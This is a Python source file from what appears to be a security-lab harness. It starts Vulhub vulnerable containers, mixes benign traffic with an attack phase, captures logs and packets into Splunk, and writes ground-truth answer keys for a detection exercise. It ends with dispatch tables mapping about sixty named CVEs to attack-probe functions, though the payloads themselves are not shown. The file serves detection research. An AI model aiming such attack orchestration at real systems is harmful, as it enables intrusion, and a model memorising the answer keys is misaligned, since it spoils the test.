    if raw and encoding in ("gzip", "deflate"):
        raw = _bounded_inflate(raw)
        if not raw:
            return f"body_decode_failed ({encoding})"
    return _body_excerpt(raw)


def _request_text(message: dict[str, Any]) -> str:
    text = f"http request {message['method']} {message['path']} HTTP/{message['version']}"
    if message.get("host"):
        text += f" host={message['host']}"
    if message.get("x_forwarded_for"):
        text += f" x_forwarded_for={message['x_forwarded_for']}"
    if message.get("cookie"):
        text += f" cookie={message['cookie']}"
    return text


def _pcap_event(
    target_host: str, index: str, source: str, start: float, text: str
) -> dict[str, Any]:
    event: dict[str, Any] = {
        "host": target_host,
        "index": index,
        "source": source,
        "sourcetype": service_log_profiles.PCAP_HTTP_SOURCETYPE,
        "event": text,
        "time": start,
    }
    return event


def _pcap_http_stream_events(
    target_host: str,
    index: str,
    pcap_path: str,
    streams: list[tuple[tuple[bytes, bytes, int, int], float, bytes]],
) -> list[dict[str, Any]]:
    """Pair reassembled TCP directions into request/response pcap events."""
    pending: dict[tuple[bytes, bytes, int, int], deque[tuple[float, str]]] = {}
    response_streams: list[tuple[tuple[bytes, bytes, int, int], float, bytes]] = []
    for key, start, stream in streams:
        if _HTTP_REQUEST_LINE_RE.match(stream[:2048]):
            response_key = (key[1], key[0], key[3], key[2])
            queue = pending.setdefault(response_key, deque())
            for message in _parse_http_messages(stream, is_request=True):
                queue.append((start, _request_text(message)))
        elif _HTTP_RESPONSE_LINE_RE.match(stream[:2048]):
            response_streams.append((key, start, stream))
    events: list[dict[str, Any]] = []
    for key, start, stream in response_streams:
        for message in _parse_http_messages(stream, is_request=False):
            queued = pending.get(key)
            request = queued.popleft() if queued else None
            text = (
                f"http response {message['status']} for {request[1]}"
                if request
                else f"http response {message['status']} for unknown request"
            )
            if message.get("body"):
                text += f" body={message['body']}"
            events.append(_pcap_event(target_host, index, pcap_path, start, text))
    for queue in pending.values():
        for start, text in queue:
            events.append(_pcap_event(target_host, index, pcap_path, start, text))
    events.sort(key=lambda event: float(event["time"]))
    return events[:_MAX_NET_EVENTS]


class _FlowSession:
    """Generic tcpdump of the target containers' traffic on the lab host for one window."""

    def __init__(self) -> None:
        self.pcap_path = ""
        self._pid_file = ""
        self._capturing = False

    def begin(self, index: str, containers: list[str]) -> dict[str, Any]:
        try:
            # `command` is a shell builtin; `pct exec 112 -- command ...` cannot exec it.
            if not lab_host._host_exec('sh -c "command -v tcpdump"').get("ok"):
                return {"status": "unavailable", "detail": "tcpdump not on the lab host"}
            ips = _container_ips(containers)
            if not ips:
                return {"status": "unavailable", "detail": "no container IP resolved"}
            self.pcap_path = f"{_FLOW_DIR}/{index}.pcap"
            self._pid_file = f"{_FLOW_DIR}/{index}.pid"
            # Every IP needs the `host` keyword; a bare first IP is a BPF syntax error here.
            host_filter = " or ".join(f"host {ip}" for ip in ips)
            script = (
                f"mkdir -p {_FLOW_DIR}; nohup timeout {_FLOW_TIMEOUT_S} "
                f"tcpdump -i any -s 0 -U -n -w {self.pcap_path} {host_filter} "
                f">/dev/null 2>&1 & echo $! > {self._pid_file}"
            )
            started = lab_host._host_exec(f"sh -c {shlex.quote(script)}", timeout=20)
            if not started.get("ok"):
                return {"status": "error", "detail": str(started.get("output", ""))[:200]}
            # tcpdump writes the savefile header on startup; a bad filter exits before it exists.
            time.sleep(1.0)
            ready = lab_host._host_exec(
                f"sh -c 'test -s {shlex.quote(self.pcap_path)}'", timeout=15
            )
            if not ready.get("ok"):
                return {
                    "status": "error",
                    "detail": "tcpdump did not create the pcap (filter/startup)",
                }
            self._capturing = True
            return {"status": "capturing", "pcap_path": self.pcap_path}
        except Exception as exc:  # noqa: BLE001 — telemetry backstop, see class doc
            return {"status": "error", "detail": str(exc)[:200]}

    def end(self, target_host: str, index: str) -> tuple[dict[str, Any], list[dict[str, Any]]]:
        if not self._capturing:
            return {"status": "idle"}, []
        self._capturing = False
        try:
            dump = lab_host._host_exec(
                "sh -c "
                + shlex.quote(
                    f"kill $(cat {self._pid_file}) 2>/dev/null; sleep 1; "
                    f"tcpdump -n -tt -q -r {self.pcap_path} 2>/dev/null | head -c {_MAX_FLOW_DUMP_BYTES}"
                ),
                timeout=120,
            )
            flows = _summarise_flows(str(dump.get("output", "")))
            events = _flow_events(target_host, index, self.pcap_path, flows)
            try:
                net_events, net_receipt = _network_telemetry(target_host, index, self.pcap_path)
            except Exception as exc:  # noqa: BLE001 — derivation must not sink the flow summary
                net_events, net_receipt = (
                    [],
                    {
                        "tool": "none",
                        "events": 0,
                        "detail": str(exc)[:200],
                    },
                )
            receipt = {
                "status": "captured",
                "pcap_path": self.pcap_path,
                "flows": len(flows),
                "events": len(events) + len(net_events),
                "network_telemetry": net_receipt,
                "truncated": len(flows) > _MAX_FLOW_EVENTS,
            }
            return receipt, events + net_events
        except Exception as exc:  # noqa: BLE001
            return {"status": "error", "detail": str(exc)[:200]}, []


def _resolve_profile_env(profile: ServiceLogProfile, compose_env: dict[str, str]) -> dict[str, str]:
    """Credentials for {KEY} argv placeholders: compose environment first, profile defaults second."""
    env = dict(profile.env_defaults)
    for key in profile.env_keys:
        if key in compose_env:
            env[key] = compose_env[key]
    return env


def _substitute_env(argv: tuple[str, ...], env: dict[str, str]) -> tuple[str, ...]:
    """Fill {KEY} argv placeholders; drop an empty -p and any unresolved placeholder."""
    unresolved = re.compile(r"\{[A-Z][A-Z0-9_]*\}")
    parts = []
    for element in argv:
        replaced = element
        for key, value in env.items():
            replaced = replaced.replace("{" + key + "}", value)
        if replaced == "-p" or unresolved.search(replaced):
            continue
        parts.append(replaced)
    return tuple(parts)


def _image_matches(repository: str, needles: tuple[str, ...]) -> bool:
    """Exact repo match, or the compose service name a vulhub-built image embeds."""
    repo = repository.casefold()
    tail = re.split(r"[-_.:/]", repo)[-1]
    return any(repo == needle.casefold() or tail == needle.casefold() for needle in needles)


class _TelemetrySession:
    """One target's service-log profile across its capture window."""

    def __init__(self) -> None:
        self.profile: ServiceLogProfile | None = None
        self.containers: list[str] = []
        self._address = ("", 0)
        self._enable: tuple[Exec | Http, ...] = ()
        self._reset: tuple[Exec | Http, ...] = ()

    def begin(
        self,
        kind: str,
        containers: list[str],
        host: str,
        port: int,
        compose_path: str | None = None,
    ) -> None:
        profile = service_log_profiles.PROFILES.get(kind)
        if profile is None:
            return
        self.profile = profile
        self._address = (host, port)
        images = _container_images(containers)
        self.containers = [c for c in containers if _image_matches(images[c], profile.images)]
        env = _resolve_profile_env(
            profile,
            _compose_service_env(compose_path, profile.images)
            if compose_path and profile.env_keys
            else {},
        )
        self._enable = tuple(
            Exec(_substitute_env(step.argv, env), step.detach) if isinstance(step, Exec) else step
            for step in profile.enable
        )
        self._reset = tuple(
            Exec(_substitute_env(step.argv, env), step.detach) if isinstance(step, Exec) else step
            for step in profile.reset
        )
        self._run(self._enable)

    def stdout_sourcetype(self, container: str) -> str | None:
        if self.profile and self.profile.log_sourcetype and container in self.containers:
            return self.profile.log_sourcetype
        return None

    def collect(self, since: float) -> list[tuple[str, Stream, str]]:
        if self.profile is None:
            return []
        collected = []
        for container in self.containers:
            for stream in self.profile.streams:
                for path in _list_container_files(container, stream.glob):
                    collected.append(
                        (path, stream, _read_container_stream(container, path, stream, since))
                    )
        return collected

    def end(self) -> None:
        """Best effort: the container is disposable, and a failed reset must not fail a capture."""
        if self.profile is None:
            return
        try:
            self._run(self._reset)
        except Exception:
            pass

    def _run(self, steps: tuple[Exec | Http, ...]) -> None:
        host, port = self._address
        for step in steps:
            if isinstance(step, Http):
                _run_profile_http(step, host, port)
            else:
                for container in self.containers:
                    _run_profile_exec(container, step)


def _stream_events(
    target_host: str, index: str, streams: list[tuple[str, Stream, str]]
) -> list[dict[str, Any]]:
    year = datetime.now(UTC).year
    events: list[dict[str, Any]] = []
    for path, stream, output in streams:
        for line in output.splitlines():
            line = line.replace("\x00", "")
            if not line.strip():
                continue
            event: dict[str, Any] = {
                "host": target_host,
                "index": index,
                "source": path,
                "sourcetype": stream.sourcetype,
                "event": line,
            }
            timestamp = _stream_time(line, stream, year)
            if timestamp is not None:
                event["time"] = timestamp
            events.append(event)
    return events


def _log_events(
    target_id: str,
    target_host: str,
    index: str,
    logs: list[tuple[str, str]],
    *,
    telemetry: _TelemetrySession,
) -> list[dict[str, Any]]:
    _target, _path, kind = _target_details(target_id)
    events: list[dict[str, Any]] = []
    year = datetime.now(UTC).year
    for container, output in logs:
        for line in output.splitlines():
            line = line.replace("\x00", "")
            if not line.strip():
                continue
            match = _DOCKER_TS_RE.match(line)
            timestamp = _safe_timestamp(match.group(1), year) if match else None
            raw = match.group(2) if match else line
            if not raw.strip():
                continue
            event: dict[str, Any] = {
                "host": target_host,
                "index": index,
                "source": f"/var/log/{kind}/stdout.log",
                "sourcetype": telemetry.stdout_sourcetype(container)
                or canonical_sourcetype(target_id, raw),
                "event": raw,
            }
            if timestamp is not None:
                event["time"] = timestamp
            events.append(event)
    return events


def _ensure_splunk_index(index: str) -> None:
    base_url = os.environ.get("LAB_SPLUNK_URL", "https://10.0.1.30:8089").rstrip("/")
    auth = (
        os.environ.get("LAB_SPLUNK_USER", "admin"),
        os.environ.get("LAB_SPLUNK_PASSWORD", ""),
    )
    response = httpx.request(
        "POST",
        f"{base_url}/services/data/indexes",
        data={"name": index, "frozenTimePeriodInSecs": "946080000"},
        auth=auth,
        timeout=30.0,
        verify=False,
    )
    if response.status_code not in {201, 409}:
        raise RuntimeError(f"Splunk index creation failed with HTTP {response.status_code}")


_CORRUPT_HOSTS = frozenset(
    {
        "2026",
        "INFO",
        "error",
        "UTC",
        "notice",
        "warn",
        "Warning",
        "WARN",
        "GMT",
        "ERROR",
        "unknown",
        "CST",
        "EST",
        "PST",
        "PDT",
        "EDT",
        "CDT",
    }
)


def _as_list(value: Any) -> list[str]:
    if value is None:
        return []
    if isinstance(value, list):
        return [str(item) for item in value]
    return [str(value)]


def _as_float(value: Any) -> float | None:
    try:
        return float(value)
    except (TypeError, ValueError):
        return None


def _find_unexpected_hosts(
    observed: list[str],
    expected: Iterable[str],
) -> list[str]:
    """Return observed hosts that do not match any expected host (exact or short-name)."""
    expected_set: set[str] = set()
    for h in expected:
        expected_set.add(h.casefold())
        expected_set.add(h.split(".")[0].casefold())
    return [
        obs
        for obs in observed
        if obs.casefold() not in expected_set and obs.split(".")[0].casefold() not in expected_set
    ]


def _verify_index_accuracy(
    index: str,
    expected_min_events: int = 1,
    expected_hosts: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Read-only post-ingest gate: count, time range and host sanity for one index."""
    base_url = os.environ.get("LAB_SPLUNK_URL", "https://10.0.1.30:8089").rstrip("/")
    auth = (
        os.environ.get("LAB_SPLUNK_USER", "admin"),
        os.environ.get("LAB_SPLUNK_PASSWORD", ""),
    )
    search = (
        f"search index={index} | stats count min(_time) as tmin max(_time) as tmax "
        "values(host) as hosts values(sourcetype) as sourcetypes"
    )
    issues: list[str] = []
    row: dict[str, Any] = {}
    try:
        response = httpx.request(
            "POST",
            f"{base_url}/services/search/jobs/export",
            data={
                "search": search,
                "earliest_time": "0",
                "latest_time": "now",
                "output_mode": "json",
            },
            auth=auth,
            timeout=60.0,
            verify=False,
        )
        if response.status_code != 200:
            issues.append(f"accuracy search failed with HTTP {response.status_code}")
        else:
            for line in response.text.splitlines():
                line = line.strip()
                if not line:
                    continue
                try:
                    payload = json.loads(line)
                except ValueError:
                    continue
                if isinstance(payload, dict) and isinstance(payload.get("result"), dict):
                    row = payload["result"]
    except httpx.HTTPError as exc:
        issues.append(f"accuracy search error: {type(exc).__name__}")
    try:
        event_count = int(row.get("count", 0))
    except (TypeError, ValueError):
        event_count = 0
    tmin = _as_float(row.get("tmin"))
    tmax = _as_float(row.get("tmax"))
    hosts = sorted(_as_list(row.get("hosts")))
    sourcetypes = sorted(_as_list(row.get("sourcetypes")))
    corrupt_hosts = [host for host in hosts if host in _CORRUPT_HOSTS]
    if event_count < expected_min_events:
        issues.append(f"event_count {event_count} < expected_min_events {expected_min_events}")
    if corrupt_hosts:
        issues.append(f"corrupt host values: {corrupt_hosts}")
    if tmin is None or tmax is None:
        issues.append("missing _time range")
    unexpected_hosts = _find_unexpected_hosts(hosts, expected_hosts) if expected_hosts else []
    if unexpected_hosts:
        issues.append(f"unexpected host values: {unexpected_hosts}")
    return {
        "passed": event_count >= expected_min_events
        and not corrupt_hosts
        and tmin is not None
        and tmax is not None
        and not unexpected_hosts,
        "event_count": event_count,
        "tmin": tmin,
        "tmax": tmax,
        "hosts": hosts,
        "sourcetypes": sourcetypes,
        "corrupt_hosts": corrupt_hosts,
        "unexpected_hosts": unexpected_hosts,
        "issues": issues,
    }


def _accuracy_gate_with_flush_poll(
    index: str,
    expected_hosts: Iterable[str] | None = None,
) -> dict[str, Any]:
    receipt = _verify_index_accuracy(index, expected_min_events=1, expected_hosts=expected_hosts)
    for _ in range(7):  # bounded ~15s wait for Splunk to flush
        if receipt["event_count"] > 0:
            break
        time.sleep(2)
        receipt = _verify_index_accuracy(
            index, expected_min_events=1, expected_hosts=expected_hosts
        )
    return receipt


def _ship_events(index: str, events: list[dict[str, Any]]) -> None:
    hec_base = os.environ.get("LAB_SPLUNK_HEC_URL", "").rstrip("/")
    token = os.environ.get("LAB_SPLUNK_HEC_TOKEN", "")
    if not hec_base or not token:
        raise RuntimeError("LAB_SPLUNK_HEC_URL and LAB_SPLUNK_HEC_TOKEN are required")
    for event in events:
        if event.get("index") != index or event.get("sourcetype") not in CANONICAL_SOURCETYPES:
            raise ValueError("refusing to ship an event outside the canonical capture envelope")
        if set(event) - {"host", "index", "source", "sourcetype", "event", "time"}:
            raise ValueError("refusing to ship event metadata beyond the zero-label envelope")
        response = httpx.request(
            "POST",
            f"{hec_base}/services/collector/event",
            json=event,
            headers={"Authorization": f"Splunk {token}"},
            timeout=30.0,
            verify=False,
        )
        if response.status_code != 200:
            raise RuntimeError(
                f"Splunk HEC rejected an event with HTTP {response.status_code}: "
                f"{response.text[:500]}"
            )
        payload = response.json()
        if payload.get("code", 0) != 0:
            raise RuntimeError(f"Splunk HEC rejected an event with code {payload.get('code')}")


def _write_answer_key(keys_dir: Path, index: str, answer: dict[str, Any]) -> Path:
    keys_dir.mkdir(parents=True, exist_ok=True)
    destination = keys_dir / f"{index}_key.json"
    temporary = destination.with_suffix(".json.tmp")
    temporary.write_text(json.dumps(answer, indent=2) + "\n")
    temporary.replace(destination)
    return destination


def _utc_timestamp() -> str:
    return datetime.now(UTC).isoformat()


def _remote_lxc_epoch() -> float:
    result = lab_host._host_exec_lxc("date -u +%s")
    output = str(result.get("output", "")).strip()
    if not result.get("ok"):
        raise RuntimeError(f"clock preflight failed on LXC 112: {output}")
    try:
        remote_now = float(output)
    except ValueError as exc:
        raise RuntimeError(f"clock preflight returned an invalid UTC epoch: {output}") from exc
    if not math.isfinite(remote_now) or remote_now < 0:
        raise RuntimeError(f"clock preflight returned an invalid UTC epoch: {output}")
    return remote_now


def _clock_sync_preflight(sync_clock: bool) -> float:
    drift = abs(time.time() - _remote_lxc_epoch())
    if drift < 10.0:
        return drift
    if not sync_clock:
        raise RuntimeError(f"clock drift is {drift:.3f}s; expected less than 10.0s")
    sync_result = lab_host._proxmox_exec("chronyc -a makestep", timeout=30)
    if not sync_result.get("ok"):
        raise RuntimeError(
            f"clock drift is {drift:.3f}s and NTP sync failed: {sync_result.get('output', '')}"
        )
    drift = abs(time.time() - _remote_lxc_epoch())
    if drift >= 10.0:
        raise RuntimeError(
            f"clock drift remains {drift:.3f}s after NTP sync; expected less than 10.0s"
        )
    return drift


def _apply_restart_override(
    kind: str,
    target_id: str,
    path: str,
    compose_path: str,
    preferred_port: int | None,
    connect_host: str,
    port: int,
    containers: list[str],
) -> tuple[dict[str, Any], str, int, list[str]]:
    """Restart under the startup-log override; restore the base stack if it breaks."""
    receipt: dict[str, Any] = {"applied": False, "override_path": "", "detail": ""}
    restore_failed: dict[str, Any] | None = None
    try:
        override_path, detail = _write_restart_override(kind, compose_path, containers)
        receipt["override_path"], receipt["detail"] = override_path, detail
        if override_path:
            retry = lab_targets.cmd_up(
                path,
                preferred_container_port=preferred_port,
                preferred_http=False,
                compose_overrides=(override_path,),
            )
            if retry.get("status") == "running":
                receipt["applied"] = True
                connect_host = str(retry.get("host") or connect_host)
                port = int(retry.get("port") or port)
                containers = _container_names(target_id, path)
            else:
                restore = lab_targets.cmd_up(
                    path, preferred_container_port=preferred_port, preferred_http=False
                )
                receipt["detail"] = f"override up failed: {str(retry.get('reason', ''))[:200]}"
                if restore.get("status") != "running":
                    restore_failed = restore
    except Exception as exc:  # logging options must not sink the capture
        receipt["detail"] = f"override skipped: {str(exc)[:200]}"
    if restore_failed is not None:
        raise RuntimeError(f"target did not recover after a failed log override: {restore_failed}")
    return receipt, connect_host, port, containers


def _capture_answer(
    target_id: str,
    target: dict[str, Any] | None,
    path: str,
    index: str,
    event_host: str,
    attack: tuple[str | None, str | None, int, dict[str, object]],
    no_attack: bool,
    clock_drift_s: float,
    benign_count: int,
    outcome: dict[str, object],
    keys_dir: Path,
) -> tuple[dict[str, Any], Path]:
    """Ground-truth answer key for one capture; the shape stays out-of-band unchanged."""
    attack_start, attack_end, attack_count, attacker_indicators = attack
    cve = (target or {}).get("cve") or _RAW_CVES.get(path.lower())
    answer = {
        "target_id": target_id,
        "attack_window": {"start": attack_start, "end": attack_end} if attack_start else None,
        "attack_start_ts": attack_start,
        "attack_end_ts": attack_end,
        "attacker_ips": [ATTACKER_IP] if not no_attack else [],
        "attacker_indicators": attacker_indicators,
        "attack_outcome": outcome,
        "target_host": event_host,
        "cve": cve if not no_attack else None,
        "mitre_techniques": ["T1190"] if (cve and not no_attack) else [],
        "clock_drift_s": clock_drift_s,
        "benign_count": benign_count,
        "attack_count": attack_count,
    }
    return answer, _write_answer_key(keys_dir, index, answer)


def _capture_window_events(
    target_id: str,
    event_host: str,
    index: str,
    containers: list[str],
    capture_start: str,
    telemetry: _TelemetrySession,
    flow: _FlowSession,
) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    """Native events for the window: logs, profile streams and the packet-capture session."""
    logs = _capture_container_logs(containers, capture_start)
    events = _log_events(target_id, event_host, index, logs, telemetry=telemetry)
    events.extend(
        _stream_events(
            event_host,
            index,
            telemetry.collect(datetime.fromisoformat(capture_start).timestamp()),
        )
    )
    flow_receipt, flow_events = flow.end(event_host, index)
    events.extend(flow_events)
    return events, flow_receipt


def run_capture(
    target_id: str,
    index: str,
    benign_requests: int = 200,
    *,
    keep_up: bool = False,
    dry_run: bool = False,
    sync_clock: bool = False,
    no_attack: bool = False,
    host_name: str | None = None,
    keys_dir: Path = KEYS_DIR,
) -> dict[str, Any]:
    _validate_request(index, benign_requests)
    target, path, kind = _target_details(target_id)
    if dry_run:
        return _dry_run_plan(target_id, index, benign_requests)
    clock_drift_s = _clock_sync_preflight(sync_clock)
    target_ref = target_id if target else path
    up_attempted = False
    primary_error = False
    capture_start = _utc_timestamp()
    telemetry = _TelemetrySession()
    flow = _FlowSession()
    try:
        up_attempted = True
        up_result = lab_targets.cmd_up(
            target_ref,
            preferred_container_port=_PREFERRED_CONTAINER_PORTS.get(kind),
            preferred_http=False,
        )
        if up_result.get("status") != "running":
            raise RuntimeError(f"target did not start: {up_result}")
        connect_host = str(
            up_result.get("host") or (target or {}).get("host") or lab_targets.LAB_VULHUB_HOST
        )
        event_host = host_name or connect_host
        port = int(up_result.get("port") or (target or {}).get("port") or 8080)
        containers = _container_names(target_id, path)
        compose_path = lab_targets._host_compose_path(path)
        restart_receipt, connect_host, port, containers = _apply_restart_override(
            kind,
            target_id,
            path,
            compose_path,
            _PREFERRED_CONTAINER_PORTS.get(kind),
            connect_host,
            port,
            containers,
        )
        telemetry.begin(kind, containers, connect_host, port, compose_path)
        flow_receipt = flow.begin(index, containers)
        benign_count = _send_benign_traffic(
            kind, connect_host, port, target_id, index, benign_requests
        )
        attack_start, attack_end, attack_count, attacker_indicators, attack_outcome = _attack_phase(
            kind, path, connect_host, port, no_attack
        )
        events, flow_receipt = _capture_window_events(
            target_id,
            event_host,
            index,
            containers,
            capture_start,
            telemetry,
            flow,
        )
        _ensure_splunk_index(index)
        _ship_events(index, events)
        expected_hosts = sorted({e["host"] for e in events}) if events else None
        accuracy_gate = _accuracy_gate_with_flush_poll(index, expected_hosts=expected_hosts)
        cve = (target or {}).get("cve") or _RAW_CVES.get(path.lower())
        answer, key_path = _capture_answer(
            target_id,
            target,
            path,
            index,
            event_host,
            (attack_start, attack_end, attack_count, attacker_indicators),
            no_attack,
            clock_drift_s,
            benign_count,
            attack_outcome,
            keys_dir,
        )
        return {
            "status": "complete",
            "container_names": containers,
            "target_host": event_host,
            "port": port,
            "clock_drift_s": clock_drift_s,
            "events_captured": len(events),
            "hec_events_accepted": len(events),
            "service_log_profile": telemetry.profile.kind if telemetry.profile else None,
            "service_log_restart": restart_receipt,
            "flow_capture": flow_receipt,
            "attack_outcome": attack_outcome,
            "answer_key_path": str(key_path),
            "answer_key": answer,
            "accuracy_gate": accuracy_gate,
        }
    except BaseException:
        primary_error = True
        raise
    finally:
        telemetry.end()
        if up_attempted and not keep_up:
            try:
                result = lab_targets.cmd_down(target_ref)
                if result.get("status") != "stopped":
                    raise RuntimeError(f"target teardown failed: {result}")
            except Exception:
                if not primary_error:
                    raise


def _parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Capture bounded Vulhub lab traffic into Splunk")
    parser.add_argument("--target", required=True, help="catalog target ID or raw Vulhub path")
    parser.add_argument("--index", required=True, help="zero-label Splunk index (hb_lab_*)")
    parser.add_argument("--benign-requests", type=int, default=200)
    parser.add_argument("--keep-up", action="store_true", help="leave the Vulhub target running")
    parser.add_argument(
        "--sync-clock",
        action="store_true",
        help="attempt NTP sync if LXC clock drift is at least 10s",
    )
    parser.add_argument(
        "--dry-run", action="store_true", help="print the plan without external actions"
    )
    parser.add_argument(
        "--no-attack",
        action="store_true",
        help="skip the attack phase; capture benign traffic only",
    )
    parser.add_argument(
        "--host-name",
        default=None,
        help="override the event host name (defaults to target IP)",
    )
    return parser


def main() -> None:
    args = _parser().parse_args()
    try:
        result = run_capture(
            args.target,
            args.index,
            args.benign_requests,
            keep_up=args.keep_up,
            dry_run=args.dry_run,
            sync_clock=args.sync_clock,
            no_attack=args.no_attack,
            host_name=args.host_name,
        )
    except Exception as exc:
        print(f"capture failed: {exc}", file=sys.stderr)
        raise SystemExit(1) from exc
    print(json.dumps(result, indent=2))


# Populate dispatch tables after all handler functions are defined.
_BENIGN_DISPATCH["redis"] = ("PING", "TIME", "DBSIZE", "INFO server")
_BENIGN_HANDLERS.update(
    {
        "redis": _redis_command,
        "postgres": _postgres_startup,
        "dns": _dns_query,
        "java_rmi": _rmi_lookup,
        "mysql": _mysql_handshake,
        "opensmtpd": _smtp_ehlo,
        "rsync": _rsync_module_list,
        "samba": _smb_negotiate,
        "rocketmq": _rocketmq_heartbeat,
        "erlang": _erlang_greeting,
        "saltstack": _salt_master_greeting,
    }
)
_ATTACK_HANDLERS.update(
    {
        "redis": _attack_redis,
        "httpd": lambda h, p: _send_web_attack_probe("httpd", h, p),
        "struts2": lambda h, p: _send_web_attack_probe("struts2", h, p),
        "spring": lambda h, p: _send_web_attack_probe("spring", h, p),
        "elasticsearch": lambda h, p: _send_web_attack_probe("elasticsearch", h, p),
        "nginx": _attack_nginx,
        "solr": _attack_solr,
        "postgres": _attack_postgres,
        "tomcat": _attack_tomcat,
        "dns": _attack_dns,
        "java_rmi": _attack_java_rmi,
        "mysql": _attack_mysql,
        "opensmtpd": _attack_smtp,
        "rsync": _attack_rsync,
        "samba": _attack_samba,
        "rocketmq": _attack_rocketmq,
        "erlang": _attack_erlang,
        "saltstack": _attack_saltstack,
    }
)
_BENIGN_FALLBACKS.update(
    {"libssh": _ssh_handshake, "openssh": _ssh_handshake, "inetutils": _telnet_connect}
)
_ATTACK_FALLBACKS.update(
    {"libssh": _attack_ssh, "openssh": _attack_ssh, "inetutils": _attack_telnet}
)
_ATTACK_PROBES_BY_PATH.update(
    {
        "thinkphp/5-rce": _attack_thinkphp_5_rce,
        "drupal/cve-2018-7600": _attack_drupal_cve_2018_7600,
        "phpunit/cve-2017-9841": _attack_phpunit_cve_2017_9841,
        "aj-report/cnvd-2024-15077": _attack_aj_report_cnvd_2024_15077,
        "apache-cxf/cve-2024-28752": _attack_apache_cxf_cve_2024_28752,
        "django/cve-2022-34265": _attack_django_cve_2022_34265,
        "flask/ssti": _attack_flask_ssti,
        "webmin/cve-2019-15107": _attack_webmin_cve_2019_15107,
        "nacos/cve-2021-29441": _attack_nacos_cve_2021_29441,
        "rails/cve-2018-3760": _attack_rails_cve_2018_3760,
        "uwsgi/cve-2018-7490": _attack_uwsgi_cve_2018_7490,
        "metabase/cve-2021-41277": _attack_metabase_cve_2021_41277,
        "vite/cve-2025-30208": _attack_vite_cve_2025_30208,
        "next.js/cve-2025-29927": _attack_nextjs_cve_2025_29927,
        "zabbix/cve-2016-10134": _attack_zabbix_cve_2016_10134,
        "joomla/cve-2023-23752": _attack_joomla_cve_2023_23752,
        "python/unpickle": _attack_python_unpickle,
        "thinkphp/5.0.23-rce": _attack_thinkphp_5_0_23_rce,
        "php/8.1-backdoor": _attack_php_8_1_backdoor,
        "php/cve-2012-1823": _attack_php_cve_2012_1823,
        "php/php_xxe": _attack_php_xxe,
        "phpmyadmin/cve-2018-12613": _attack_phpmyadmin_cve_2018_12613,
        "rails/cve-2019-5418": _attack_rails_cve_2019_5418,
        "nexus/cve-2024-4956": _attack_nexus_cve_2024_4956,
        "grafana/cve-2021-43798": _attack_grafana_cve_2021_43798,
        "glassfish/cve-2017-1000028": _attack_glassfish_cve_2017_1000028,
        "jetty/cve-2021-28169": _attack_jetty_cve_2021_28169,
        "node/cve-2017-14849": _attack_node_cve_2017_14849,
        "minio/cve-2023-28432": _attack_minio_cve_2023_28432,
        "influxdb/cve-2019-20933": _attack_influxdb_cve_2019_20933,
        "couchdb/cve-2017-12635": _attack_couchdb_cve_2017_12635,
        "teamcity/cve-2024-27198": _attack_teamcity_cve_2024_27198,
        "docker/unauthorized-rce": _attack_docker_unauthorized_rce,
        "langflow/cve-2025-3248": _attack_langflow_cve_2025_3248,
        "appweb/cve-2018-8715": _attack_appweb_cve_2018_8715,
        "shiro/cve-2020-1957": _attack_shiro_cve_2020_1957,
        "owncloud/cve-2023-49103": _attack_owncloud_cve_2023_49103,
        "geoserver/cve-2023-25157": _attack_geoserver_cve_2023_25157,
        "confluence/cve-2019-3396": _attack_confluence_cve_2019_3396,
        "confluence/cve-2021-26084": _attack_confluence_cve_2021_26084,
        "confluence/cve-2022-26134": _attack_confluence_cve_2022_26134,
        "confluence/cve-2023-22527": _attack_confluence_cve_2023_22527,
        "flink/cve-2020-17519": _attack_flink_cve_2020_17519,
        "coldfusion/cve-2010-2861": _attack_coldfusion_cve_2010_2861,
        "coldfusion/cve-2023-26360": _attack_coldfusion_cve_2023_26360,
        "craftcms/cve-2023-41892": _attack_craftcms_cve_2023_41892,
        "hugegraph/cve-2024-27348": _attack_hugegraph_cve_2024_27348,
        "hugegraph/cve-2024-43441": _attack_hugegraph_cve_2024_43441,
        "elasticsearch/cve-2014-3120": _attack_elasticsearch_cve_2014_3120,
        "elasticsearch/cve-2015-1427": _attack_elasticsearch_cve_2015_1427,
        "elasticsearch/cve-2015-3337": _attack_elasticsearch_cve_2015_3337,
        "jimureport/cve-2023-4450": _attack_jimureport_cve_2023_4450,
        "jenkins/cve-2024-23897": _attack_jenkins_cve_2024_23897,
        "superset/cve-2023-27524": _attack_superset_cve_2023_27524,
        "gradio/cve-2024-1561": _attack_gradio_cve_2024_1561,
        "gradio/cve-2023-51449": _attack_gradio_cve_2023_51449,
        "pgadmin/cve-2022-4223": _attack_pgadmin_cve_2022_4223,
        "dataease/cve-2024-56511": _attack_dataease_cve_2024_56511,
        "gitea/1.4-rce": _attack_gitea_1_4_rce,
    }
)


if __name__ == "__main__":
    main()
